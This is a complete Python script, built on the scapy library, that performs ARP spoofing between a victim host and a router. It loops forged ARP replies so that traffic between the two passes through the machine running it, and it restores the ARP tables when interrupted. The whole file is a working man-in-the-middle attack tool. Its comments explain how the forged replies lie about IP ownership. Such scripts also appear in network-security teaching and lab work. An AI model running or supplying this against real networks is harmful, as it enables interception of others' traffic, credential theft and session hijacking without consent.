from scapy.all import *
import sys

def arp_spoof(dest_ip, dest_mac, source_ip):
  # op=2 is an ARP reply ("is-at"). hwsrc is left out so scapy fills in our
  # real MAC -- we only lie about which IP (source_ip) that MAC belongs to.
  packet = ARP(op=2, psrc=source_ip, hwdst=dest_mac, pdst=dest_ip)
  send(packet, verbose=False)

def arp_restore(dest_ip, dest_mac, source_ip, source_mac):
  packet = ARP(op=2, hwsrc=source_mac,
               psrc=source_ip, hwdst=dest_mac, pdst=dest_ip)
  send(packet, count=5, verbose=False)

def main():
  victim_ip = sys.argv[1]
  router_ip = sys.argv[2]
  victim_mac = getmacbyip(victim_ip)
  router_mac = getmacbyip(router_ip)

  if victim_mac is None or router_mac is None:
    print("Could not resolve one of the MAC addresses. Check the IPs are up.")
    sys.exit(1)

  try:
    print("Sending spoofed ARP packets")
    while True:
      arp_spoof(victim_ip, victim_mac, router_ip)
      arp_spoof(router_ip, router_mac, victim_ip)
      time.sleep(2)
  except KeyboardInterrupt:
    print("Restoring ARP tables")
    arp_restore(router_ip, router_mac, victim_ip, victim_mac)
    arp_restore(victim_ip, victim_mac, router_ip, router_mac)
    quit()

main()
